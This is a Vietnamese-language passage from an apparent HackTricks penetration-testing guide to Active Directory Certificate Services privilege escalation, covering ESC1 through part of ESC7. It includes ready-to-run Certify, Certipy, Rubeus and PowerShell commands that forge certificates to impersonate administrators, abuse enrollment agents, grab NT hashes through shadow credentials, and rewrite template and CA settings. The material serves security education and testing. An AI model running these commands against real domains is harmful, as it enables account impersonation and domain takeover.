# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Leo thang đặc quyền trong miền AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Đây là bản tóm tắt các phần về kỹ thuật leo thang đặc quyền trong những bài viết sau:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Mẫu chứng chỉ cấu hình sai - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Giải thích

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Giải thích về mẫu chứng chỉ cấu hình sai - ESC1

- **Enterprise CA cấp quyền đăng ký chứng chỉ cho người dùng có đặc quyền thấp.**
- **Không yêu cầu người quản lý phê duyệt.**
- **Không cần chữ ký của nhân sự được ủy quyền.**
- **Bộ mô tả bảo mật trên các mẫu chứng chỉ được thiết lập quá rộng, cho phép người dùng có đặc quyền thấp có được quyền đăng ký chứng chỉ.**
- **Các mẫu chứng chỉ được cấu hình để xác định những EKU cho phép xác thực:**
  - Các mã định danh Extended Key Usage (EKU) như Client Authentication (OID 1.3.6.1.5.5.7.3.2), PKINIT Client Authentication (1.3.6.1.5.2.3.4), Smart Card Logon (OID 1.3.6.1.4.1.311.20.2.2), Any Purpose (OID 2.5.29.37.0), hoặc không có EKU (SubCA) được đưa vào.
- **Mẫu cho phép người yêu cầu đưa subjectAltName vào Certificate Signing Request (CSR):**
  - Active Directory (AD) ưu tiên subjectAltName (SAN) trong chứng chỉ để xác minh danh tính nếu trường này hiện diện. Điều này có nghĩa là khi chỉ định SAN trong CSR, người yêu cầu có thể xin cấp chứng chỉ để mạo danh bất kỳ người dùng nào (ví dụ: quản trị viên miền). Khả năng người yêu cầu được chỉ định SAN hay không được thể hiện trong đối tượng AD của mẫu chứng chỉ thông qua thuộc tính `mspki-certificate-name-flag`. Thuộc tính này là một bitmask; sự hiện diện của cờ `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` cho phép người yêu cầu chỉ định SAN.

> [!CAUTION]
> Các thiết lập này cho thấy một mẫu có thể thuộc diện ESC1, chứ không có nghĩa là đã hình thành một con đường mạo danh hoàn chỉnh. Hãy kiểm tra xem principal mục tiêu có thể đăng ký chứng chỉ tại một CA phát hành mẫu đó hay không, CA có cho phép đăng ký chứng chỉ hay không, và chứng chỉ được cấp có đáp ứng các quy tắc ánh xạ SID chặt chẽ của điểm cuối xác thực hay không. Các KDC đã được vá hiện nay có thể từ chối UPN được yêu cầu khi SID của chứng chỉ không khớp với mục tiêu; xem [hướng dẫn của Microsoft về ánh xạ chứng chỉ](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Quyền đăng ký chứng chỉ được cấp cho **Domain Computers** có thể khiến một danh tính máy tính được chuẩn bị trước đủ điều kiện, ngay cả khi người dùng ban đầu không thể đăng ký chứng chỉ. Hãy đánh giá riêng các quyền của principal máy tính. Kiểm tra `msPKI-Minimal-Key-Size` trước khi gửi yêu cầu: một mẫu yêu cầu khóa RSA 4096 bit sẽ từ chối khóa mặc định 2048 bit của ứng dụng khách. SID mục tiêu được cung cấp trong yêu cầu chỉ có thể khắc phục tình trạng SID không khớp khi CA và KDC chấp nhận chứng chỉ cùng phép ánh xạ tạo ra; chỉ riêng các cờ của mẫu hoặc một ACE Enroll đều không chứng minh được điều đó.

Tính năng này đôi khi được bật để hỗ trợ các sản phẩm hoặc dịch vụ triển khai tạo chứng chỉ HTTPS hoặc chứng chỉ máy chủ ngay khi cần, hoặc do người cấu hình chưa hiểu rõ.

Cần lưu ý rằng việc tạo chứng chỉ bằng tùy chọn này sẽ kích hoạt một cảnh báo. Điều này không xảy ra khi một mẫu chứng chỉ hiện có (chẳng hạn như mẫu `WebServer`, vốn đã bật `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) được sao chép rồi chỉnh sửa để thêm một OID xác thực.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Khai thác

Để **tìm các mẫu chứng chỉ dễ bị tấn công**, bạn có thể chạy:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Để **khai thác lỗ hổng này nhằm mạo danh quản trị viên**, có thể chạy:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Sau đó, bạn có thể chuyển đổi **chứng chỉ được tạo sang định dạng `.pfx`** và dùng chứng chỉ đó để **xác thực lại bằng Rubeus hoặc certipy**:<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Các tệp thực thi Windows "Certreq.exe" và "Certutil.exe" có thể được dùng để tạo PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Có thể liệt kê các mẫu chứng chỉ trong schema cấu hình của AD Forest bằng cách chạy truy vấn LDAP sau. Cụ thể, truy vấn này tìm những mẫu không yêu cầu phê duyệt hoặc chữ ký, có EKU Client Authentication hoặc Smart Card Logon, và có cờ `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` được bật:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Mẫu chứng chỉ được cấu hình sai - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Giải thích

Kịch bản lạm dụng thứ hai là một biến thể của kịch bản đầu tiên:

1. Enterprise CA cấp quyền đăng ký chứng chỉ cho người dùng có đặc quyền thấp.
2. Yêu cầu phê duyệt của người quản lý bị vô hiệu hóa.
3. Yêu cầu về chữ ký được ủy quyền bị bỏ qua.
4. Bộ mô tả bảo mật quá dễ dãi trên mẫu chứng chỉ cấp quyền đăng ký chứng chỉ cho người dùng có đặc quyền thấp.
5. **Mẫu chứng chỉ được cấu hình để bao gồm Any Purpose EKU hoặc không có EKU.**

**Any Purpose EKU** cho phép kẻ tấn công lấy chứng chỉ để sử dụng cho **bất kỳ mục đích nào**, bao gồm xác thực máy khách, xác thực máy chủ, ký mã, v.v. Có thể sử dụng cùng **kỹ thuật được dùng cho ESC3** để khai thác kịch bản này.

Các chứng chỉ **không có EKU** hoạt động như chứng chỉ CA cấp dưới, có thể bị khai thác cho **bất kỳ mục đích nào** và **cũng có thể được dùng để ký các chứng chỉ mới**. Do đó, kẻ tấn công có thể sử dụng chứng chỉ CA cấp dưới để chỉ định EKU hoặc các trường tùy ý trong chứng chỉ mới.

Tuy nhiên, các chứng chỉ mới được tạo để **xác thực miền** sẽ không hoạt động nếu CA cấp dưới không được đối tượng **`NTAuthCertificates`** tin cậy; đây là cấu hình mặc định. Dù vậy, kẻ tấn công vẫn có thể tạo **các chứng chỉ mới với bất kỳ EKU nào** và các giá trị chứng chỉ tùy ý. Những chứng chỉ này có thể bị **lạm dụng** cho nhiều mục đích (ví dụ: ký mã, xác thực máy chủ, v.v.) và có thể gây ra những hệ quả đáng kể đối với các ứng dụng khác trong mạng như SAML, AD FS hoặc IPSec.<sup>[[6]](#references)</sup>

Để liệt kê các mẫu phù hợp với kịch bản này trong lược đồ cấu hình của AD Forest, có thể chạy truy vấn LDAP sau:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Các mẫu Enrollment Agent được cấu hình sai - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Giải thích

Kịch bản này giống hai kịch bản đầu tiên nhưng **lạm dụng** một **EKU khác** (Certificate Request Agent) và **2 mẫu khác nhau** (do đó có 2 nhóm điều kiện cần đáp ứng),

**EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), được gọi là **Enrollment Agent** trong tài liệu của Microsoft, cho phép một principal **đăng ký** **chứng chỉ** **thay mặt người dùng khác**.

**“Enrollment Agent”** đăng ký theo một **mẫu** như vậy và dùng **chứng chỉ thu được để đồng ký CSR thay mặt người dùng khác**. Sau đó, agent **gửi** **CSR đã được đồng ký** đến CA để đăng ký theo một **mẫu** **cho phép “đăng ký thay mặt”**, và CA trả về một **chứng chỉ thuộc về người dùng “khác”**.<sup>[[6]](#references)</sup>

**Điều kiện 1:**

- Enterprise CA cấp quyền đăng ký cho người dùng có đặc quyền thấp.
- Không yêu cầu người quản lý phê duyệt.
- Không yêu cầu chữ ký được ủy quyền.
- Bộ mô tả bảo mật của mẫu chứng chỉ cho phép quá rộng, cấp quyền đăng ký cho người dùng có đặc quyền thấp.
- Mẫu chứng chỉ có EKU Certificate Request Agent, cho phép yêu cầu các mẫu chứng chỉ khác thay mặt các principal khác.

**Điều kiện 2:**

- Enterprise CA cấp quyền đăng ký cho người dùng có đặc quyền thấp.
- Bỏ qua bước phê duyệt của người quản lý.
- Mẫu đích phiên bản 1 có thể chấp nhận enrollment agent mà không có các cơ chế kiểm soát chi tiết hơn về chính sách cấp phát của các phiên bản mới; đối với phiên bản 2 trở lên, hãy đánh giá các yêu cầu cấp phát theo chính sách ứng dụng và chữ ký được ủy quyền của mẫu, thay vì loại trừ mẫu chỉ dựa trên phiên bản.
- Một EKU được định nghĩa trong mẫu chứng chỉ cho phép xác thực miền.
- CA không áp dụng các hạn chế đối với enrollment agent.

Mẫu đích cũng phải được CA đã chọn công bố, cho phép tài khoản đích đăng ký và hỗ trợ mục đích xác thực miền dự kiến. Hãy kiểm tra các thuộc tính subject/SAN bắt buộc trên tài khoản đó; ví dụ, một mẫu tạo email cho subject từ AD không thể cấp chứng chỉ cho tài khoản không có giá trị `mail` bắt buộc. Chỉ có chứng chỉ của agent là chưa đủ để đáp ứng các điều kiện này của mẫu đích.

### <span class="translation-source-anchor" id="abuse-1"></span>Khai thác

Bạn có thể dùng [**Certify**](https://github.com/GhostPack/Certify) hoặc [**Certipy**](https://github.com/ly4k/Certipy) để khai thác kịch bản này:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Các **người dùng** được phép **lấy** **chứng chỉ enrollment agent**, các template mà **enrollment agent** được phép đăng ký, và các **tài khoản** mà enrollment agent có thể thay mặt có thể bị CA doanh nghiệp giới hạn. Việc này được thực hiện bằng cách mở `certsrc.msc` **snap-in**, **nhấp chuột phải vào CA**, **nhấp vào Properties**, rồi **chuyển** đến tab “Enrollment Agents”.

Tuy nhiên, cần lưu ý rằng cài đặt **mặc định** của CA là “**Do not restrict enrollment agents**”. Khi quản trị viên bật giới hạn đối với enrollment agent bằng cách đặt thành “Restrict enrollment agents”, cấu hình mặc định vẫn cực kỳ dễ dãi. Cấu hình này cho phép **Everyone** đăng ký tất cả template với tư cách bất kỳ ai.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>Các PoC PowerShell chỉ dành cho Windows với Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) khai thác ESC1 và ESC2/ESC3 mà không cần Certify hoặc Certipy. Các script của công cụ tạo khóa RSA 2048 bit có thể xuất bằng COM API `X509Enrollment`, tạo yêu cầu PKCS#10, tìm `pKIEnrollmentService` đầu tiên qua LDAP, gửi yêu cầu đó qua `CertificateAuthority.Request`, cài đặt phản hồi vào `Cert:\CurrentUser\My`, và xuất tệp PFX được mã hóa Base64. Script ESC1 thêm một UPN SAN do kẻ tấn công chọn (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, giá trị `0xb`), trong khi các script ESC2/ESC3 dùng chứng chỉ đầu tiên để ký yêu cầu PKCS#7 thay mặt người khác.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Các script in ra chuỗi Base64 của **PFX**, trong đó có khóa riêng, để sử dụng trực tiếp với Rubeus. Đừng thay thế nó bằng `[Convert]::ToBase64String($cert.RawData)`: `RawData` chỉ mã hóa chứng chỉ công khai và không thể ký yêu cầu PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Kiểm soát truy cập đối với mẫu chứng chỉ dễ bị tấn công - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Giải thích**

**Bộ mô tả bảo mật** trên **các mẫu chứng chỉ** xác định **quyền** mà các **đối tượng bảo mật AD** cụ thể có đối với mẫu.

Nếu **kẻ tấn công** có **quyền** cần thiết để **sửa đổi** một **mẫu** và **tạo ra** bất kỳ **cấu hình sai có thể bị khai thác** nào được nêu trong **các phần trước**, việc leo thang đặc quyền có thể xảy ra.

Các quyền đáng chú ý áp dụng cho mẫu chứng chỉ bao gồm:<sup>[[6]](#references)</sup>

- **Owner:** Cấp quyền kiểm soát ngầm định đối với đối tượng, cho phép sửa đổi mọi thuộc tính.
- **FullControl:** Cấp toàn quyền đối với đối tượng, bao gồm khả năng sửa đổi mọi thuộc tính.
- **WriteOwner:** Cho phép đổi chủ sở hữu của đối tượng thành một đối tượng bảo mật do kẻ tấn công kiểm soát.
- **WriteDacl:** Cho phép điều chỉnh các quyền kiểm soát truy cập, có thể cấp cho kẻ tấn công quyền FullControl.
- **WriteProperty:** Cho phép chỉnh sửa mọi thuộc tính của đối tượng.

Đồng thời, hãy xem xét DACL trên container `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Một ACE `CreateChild` phù hợp, có phạm vi áp dụng cho [lớp `pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), hoặc quyền kiểm soát toàn diện ở phạm vi rộng, có thể cho phép tạo một đối tượng mẫu mới. [Microsoft nêu trong tài liệu](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) rằng container này chứa các đối tượng mẫu đó. Hãy xem xét các ACE từ chối tương ứng và cơ chế kế thừa trước khi kết luận liệu việc tạo đối tượng có hiệu lực hay không. Bản thân một mẫu được tạo ra không tự động cấp chứng chỉ: một CA phải công bố mẫu đó, đối tượng bảo mật gửi yêu cầu cần có quyền đăng ký cấp chứng chỉ, và chứng chỉ phải được ánh xạ tới đúng danh tính dự định tại điểm cuối xác thực.

### <span class="translation-source-anchor" id="abuse-2"></span>Khai thác

Để xác định các đối tượng bảo mật có quyền chỉnh sửa mẫu và các đối tượng PKI khác, hãy liệt kê bằng Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Một ví dụ về leo thang đặc quyền tương tự ví dụ trước:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 xảy ra khi một người dùng có quyền ghi đối với một mẫu chứng chỉ. Chẳng hạn, quyền này có thể bị lợi dụng để ghi đè cấu hình của mẫu chứng chỉ, khiến mẫu dễ bị khai thác bằng ESC1.

Một mẫu vốn cho phép người đăng ký cung cấp chủ thể nhưng chỉ có mục đích sử dụng Server Authentication thì bản thân nó không phải là mẫu dùng để đăng nhập người dùng. Nếu có quyền kiểm soát mẫu có hiệu lực, kẻ tấn công có thể thay đổi các EKU xác thực hoặc chính sách ứng dụng của mẫu trước khi yêu cầu chứng chỉ; [Microsoft có tài liệu mô tả mục đích đăng nhập của Smartcard Logon EKU](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Hãy xác minh rằng CA công bố mẫu đã sửa đổi, người yêu cầu có thể đăng ký cấp chứng chỉ, các yêu cầu phê duyệt/chữ ký được đáp ứng và chứng chỉ được cấp ánh xạ tới tài khoản dự định. Đặc biệt, [các domain controller đã được vá ở chế độ Full Enforcement](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) từ chối chứng chỉ không có ánh xạ mạnh; việc thêm UPN của tài khoản mục tiêu vào yêu cầu không vượt qua được yêu cầu đó.

Như có thể thấy trong đường dẫn ở trên, chỉ `JOHNPC` có các quyền này, nhưng người dùng của chúng ta là `JOHN` có cạnh `AddKeyCredentialLink` mới dẫn đến `JOHNPC`. Vì kỹ thuật này liên quan đến chứng chỉ, tôi cũng đã triển khai cách tấn công này, được gọi là [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Sau đây là một cái nhìn sơ lược về lệnh `shadow auto` của Certipy dùng để lấy NT hash của nạn nhân.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** có thể ghi đè cấu hình của một mẫu chứng chỉ chỉ bằng một lệnh. Theo **mặc định**, Certipy sẽ **ghi đè** cấu hình để khiến mẫu chứng chỉ **dễ bị tấn công theo ESC1**. Chúng ta cũng có thể sử dụng **`-save-old` làm tham số để lưu cấu hình cũ**, điều này sẽ hữu ích cho việc **khôi phục** cấu hình sau cuộc tấn công.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Kiểm soát truy cập đối tượng PKI dễ bị tấn công - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Giải thích

Mạng lưới rộng lớn gồm các mối quan hệ dựa trên ACL có liên kết với nhau, bao gồm nhiều đối tượng ngoài mẫu chứng chỉ và cơ quan cấp chứng chỉ, có thể ảnh hưởng đến tính bảo mật của toàn bộ hệ thống AD CS. Những đối tượng có thể tác động đáng kể đến bảo mật này bao gồm:

- Đối tượng máy tính AD của máy chủ CA, có thể bị xâm phạm thông qua các cơ chế như S4U2Self hoặc S4U2Proxy.
- Máy chủ RPC/DCOM của máy chủ CA.
- Bất kỳ đối tượng AD con hoặc container nào nằm trong đường dẫn container cụ thể `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Đường dẫn này bao gồm, nhưng không giới hạn ở, các container và đối tượng như container Certificate Templates, container Certification Authorities, đối tượng NTAuthCertificates và container Enrollment Services.

Tính bảo mật của hệ thống PKI có thể bị xâm phạm nếu kẻ tấn công có đặc quyền thấp giành được quyền kiểm soát bất kỳ thành phần quan trọng nào trong số này.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Giải thích

Chủ đề được thảo luận trong [**bài viết của CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) cũng đề cập đến những tác động của cờ **`EDITF_ATTRIBUTESUBJECTALTNAME2`**, như Microsoft đã trình bày. Khi được kích hoạt trên một Cơ quan cấp chứng chỉ (CA), cấu hình này cho phép đưa **các giá trị do người dùng xác định** vào **tên thay thế của chủ thể** cho **bất kỳ yêu cầu nào**, kể cả các yêu cầu được tạo từ Active Directory®. Do đó, cơ chế này cho phép **kẻ xâm nhập** đăng ký chứng chỉ thông qua **bất kỳ mẫu nào** được thiết lập cho việc **xác thực** trong domain—cụ thể là những mẫu cho phép người dùng **không có đặc quyền** đăng ký, chẳng hạn như mẫu User tiêu chuẩn. Kết quả là kẻ xâm nhập có thể lấy được một chứng chỉ cho phép họ xác thực với tư cách quản trị viên domain hoặc **bất kỳ thực thể đang hoạt động nào khác** trong domain.<sup>[[9]](#references)</sup>

**Lưu ý**: Cách thêm **tên thay thế** vào Yêu cầu ký chứng chỉ (CSR) thông qua đối số `-attrib "SAN:"` trong `certreq.exe` (được gọi là “Cặp tên-giá trị”) **khác** với chiến lược khai thác SAN trong ESC1. Ở đây, điểm khác biệt nằm ở **cách thông tin tài khoản được đóng gói**—trong một thuộc tính của chứng chỉ, thay vì trong một phần mở rộng.

### <span class="translation-source-anchor" id="abuse-3"></span>Khai thác

Để xác minh thiết lập này có được kích hoạt hay không, các tổ chức có thể sử dụng lệnh sau với `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Thao tác này về cơ bản sử dụng **truy cập registry từ xa**, vì vậy có thể áp dụng một cách tiếp cận khác:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Các công cụ như [**Certify**](https://github.com/GhostPack/Certify) và [**Certipy**](https://github.com/ly4k/Certipy) có thể phát hiện cấu hình sai này và khai thác nó:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Để thay đổi các cài đặt này, nếu có quyền **quản trị miền** hoặc quyền tương đương, có thể chạy lệnh sau từ bất kỳ máy trạm nào:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Để vô hiệu hóa cấu hình này trong môi trường của bạn, có thể xóa cờ bằng cách:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Sau các bản cập nhật bảo mật tháng 5 năm 2022, các **chứng chỉ** mới được cấp sẽ chứa một **tiện ích mở rộng bảo mật** bao gồm **thuộc tính `objectSid` của người yêu cầu**. Đối với ESC1, SID này được suy ra từ SAN được chỉ định. Tuy nhiên, đối với **ESC6**, SID phản ánh **`objectSid` của người yêu cầu**, chứ không phải SAN.\
> Để khai thác ESC6, hệ thống cần dễ bị ảnh hưởng bởi ESC10 (Ánh xạ chứng chỉ yếu), trong đó **SAN được ưu tiên hơn tiện ích mở rộng bảo mật mới**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Kiểm soát truy cập của Tổ chức phát hành chứng chỉ dễ bị tấn công - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Tấn công 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Giải thích

Việc kiểm soát truy cập đối với một tổ chức phát hành chứng chỉ được duy trì thông qua một tập hợp quyền chi phối các thao tác của CA. Có thể xem các quyền này bằng cách truy cập `certsrv.msc`, nhấp chuột phải vào một CA, chọn thuộc tính, rồi chuyển đến tab Bảo mật. Ngoài ra, có thể liệt kê các quyền bằng mô-đun PSPKI với các lệnh như:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Điều này cho biết các quyền chính, cụ thể là **`ManageCA`** và **`ManageCertificates`**, tương ứng với các vai trò “quản trị viên CA” và “Người quản lý chứng chỉ”.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Lạm dụng

Có quyền **`ManageCA`** đối với một CA cho phép principal thao tác từ xa với các thiết lập bằng PSPKI. Việc này bao gồm bật cờ **`EDITF_ATTRIBUTESUBJECTALTNAME2`** để cho phép chỉ định SAN trong bất kỳ template nào, một yếu tố then chốt để leo thang đặc quyền trong domain.

Có thể đơn giản hóa quy trình này bằng cách dùng cmdlet **Enable-PolicyModuleFlag** của PSPKI, cho phép sửa đổi mà không cần tương tác trực tiếp với GUI.

Có quyền **`ManageCertificates`** cho phép phê duyệt các yêu cầu đang chờ xử lý, qua đó vô hiệu hóa hiệu quả biện pháp bảo vệ "phê duyệt của người quản lý chứng chỉ CA".

Có thể kết hợp các module **Certify** và **PSPKI** để yêu cầu, phê duyệt và tải xuống một chứng chỉ:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Tấn công 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Giải thích

> [!WARNING]
> Trong **cuộc tấn công trước**, quyền **`Manage CA`** đã được dùng để **bật** cờ **EDITF_ATTRIBUTESUBJECTALTNAME2** nhằm thực hiện **tấn công ESC6**, nhưng thay đổi này sẽ không có hiệu lực cho đến khi dịch vụ CA (`CertSvc`) được khởi động lại. Khi một người dùng có quyền truy cập `Manage CA`, người dùng đó cũng được phép **khởi động lại dịch vụ**. Tuy nhiên, điều đó **không có nghĩa là người dùng có thể khởi động lại dịch vụ từ xa**. Hơn nữa, E**SC6 có thể không hoạt động ngay** trong hầu hết các môi trường đã được vá do các bản cập nhật bảo mật tháng 5 năm 2022.

Vì vậy, một cuộc tấn công khác được trình bày ở đây.

Điều kiện tiên quyết:

- Chỉ cần quyền **`ManageCA`**
- Quyền **`Manage Certificates`** (có thể được cấp từ **`ManageCA`**)
- Mẫu chứng chỉ **`SubCA`** phải được **bật** (có thể được bật từ **`ManageCA`**)

Kỹ thuật này dựa trên thực tế là người dùng có quyền truy cập `Manage CA` _và_ `Manage Certificates` có thể **phát hành các yêu cầu cấp chứng chỉ đã bị từ chối**. Mẫu chứng chỉ **`SubCA`** **dễ bị tấn công theo ESC1**, nhưng **chỉ quản trị viên** mới có thể đăng ký mẫu này. Do đó, một **người dùng** có thể **yêu cầu** đăng ký mẫu **`SubCA`** — yêu cầu này sẽ **bị từ chối** — nhưng **sau đó được người quản lý phê duyệt cấp chứng chỉ**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Khai thác

Bạn có thể **tự cấp cho mình quyền truy cập `Manage Certificates`** bằng cách thêm người dùng của mình làm một officer mới.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Mẫu **`SubCA`** có thể được **bật trên CA** bằng tham số `-enable-template`. Theo mặc định, mẫu `SubCA` được bật.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
